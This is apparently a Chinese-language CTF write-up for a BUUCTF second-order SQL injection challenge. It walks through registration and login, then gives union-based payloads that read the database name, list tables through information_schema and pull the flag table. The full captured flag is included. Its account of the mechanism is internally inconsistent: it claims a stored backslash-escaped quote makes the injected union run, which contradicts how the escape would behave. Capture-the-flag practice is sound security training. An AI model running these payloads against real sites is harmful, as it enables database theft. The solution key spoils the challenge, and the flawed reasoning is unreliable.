# October 2019 Twice SQL Injection · 二次注入

- 日期：2026-11-12（连刷 20 题 · 第 20 题）
- 方向：Web / SQL 二次注入（BUUCTF）
- 结果：`accepted=true`，1 分，attempt=1
- flag：`CTF2{10754c75-916b-4da3-aea7-8acaef5a36bb}`

## 信号

1. 注册（`?action=reg`）→ 登录（`?action=login`）→ 页面出现 `Info` 与 `?action=change`（POST `info`）。
2. `info` 字段写入 `1' union select database()#`，页面回显的是 `1\' union select database()#`——**转义后的原文**，说明写入被转义。
3. 但登录成功的判定里，同样的 username 却触发了 union。

## 假设与排序

- **H1**：二次注入——写入时转义（`\'`），读取时把库里的值**原样拼接**，反斜杠在第二次"复活"。
- H2：`info` 字段直接注入 → 回显带 `\'`，转义生效，排除。
- H3：detail/列表的 id 注入 → `intval` 强转，无效。

## 验证

注册用户名 `1' union select 1#` + 密码 `p1`，再用同一串登录：

```
Info 1     <- union 的第一列被当成 info 显示
```

说明登录后的查询是 `where user='<库里的用户名>'`，而库里的值是 `1\' union select 1#`，拼进去变成 `user='1\' union select 1#'` → 引号被反斜杠转义 → `1' union select 1#` 作为字符串后的 union 生效。

爆数据：

```
1' union select database()#                        -> ctftraining
1' union select group_concat(table_name) from information_schema.tables where table_schema=database()#
                                                   -> flag,news,users
1' union select flag from flag#                    -> CTF2{10754c75-...}
```

## 突破口

"转义"只在**写入的那一次**有效。数据落库后变成普通字节，第二次读出来再拼 SQL 时，反斜杠的作用对象变成了**查询语句里的引号**——同一串字符，两次语义完全不同。

## 陷阱

- 看到回显 `1\'` 会直接判定"注入失败"，但它恰恰是二次注入的**证据**（说明值被完整存下来了）。
- `flag` 表只有 `flag` 一列，`users` 表在 `ctftraining` 库里；跨题时库名不固定，先 `database()` 确认。
